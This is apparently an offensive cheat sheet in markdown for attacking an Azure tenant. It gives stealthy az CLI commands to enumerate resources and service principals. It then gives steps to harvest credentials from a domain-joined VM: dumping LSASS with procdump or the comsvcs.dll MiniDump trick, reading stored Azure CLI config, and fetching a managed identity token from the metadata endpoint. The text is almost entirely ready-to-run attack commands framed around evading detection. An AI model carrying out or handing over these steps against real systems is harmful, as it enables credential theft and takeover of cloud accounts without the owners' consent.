# Initial Access & Enumeration (Low Noise)
## ## 1. Resource Discovery via Contributor Role
###  Enumerate your accessible scope silently
`az account show --query "user.name" -o tsv  # Confirm your identity`
`az resource list --query "[].{ResourceGroup:resourceGroup,Type:type,Name:name,Location:location}" --output table`

###  Map all accessible subscriptions/resources
`az account list --output table`
`az vm list --show-details --query "[].{Name:name,ResourceGroup:resourceGroup,OS:storageProfile.osDisk.osType,PublicIP:networkProfile.networkInterfaces[0].ipConfigurations[0].publicIPAddress.configuration.publicIPAddresses[0].ipAddress}" --output table`

## 2. Stealthy Service Principal Enumeration
### List service principals you can impersonate (contributor often allows this)
`az ad sp list --filter "appOwnerOrganizationId eq '$(az ad signed-in-user show --query id -o tsv)'" --query "[].{Name:displayName,AppId:appId,ObjectId:objectId}" --output table`

### Check for high-priv SPs in accessible RGs
`az ad sp list --all --query "[?starts_with(displayName, 'Azure') || contains(displayName, 'Contributor')].{Name:displayName,AppId:appId}" --output table`

###  Domain Admin → Azure Privilege Escalation
## 3. RDP to Domain-Joined VM → Azure Cred Harvest
Since you're domain admin on adcloud (AWS-hosted) with RDP access to Azure VM:

### # On RDP'd Azure VM (run as domain admin)
1. Harvest Azure creds from LSASS (mimikatz alternative using native tools)
`procdump.exe -ma lsass.exe lsass.dmp  # Download dump to Kali`
`# OR stealthier:`
`rundll32 C:\Windows\System32\comsvcs.dll, MiniDump 720 lsass.dmp full`

2. Extract Azure CLI tokens
`az account show  # Capture accessToken`
`type $env:USERPROFILE\.Azure\config  # Service principal creds`

# 3. PowerShell: Get managed identity token if VM has it
`$response = Invoke-RestMethod -Headers @{"Metadata"="true"} "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"`
`$token = $response.access_token`

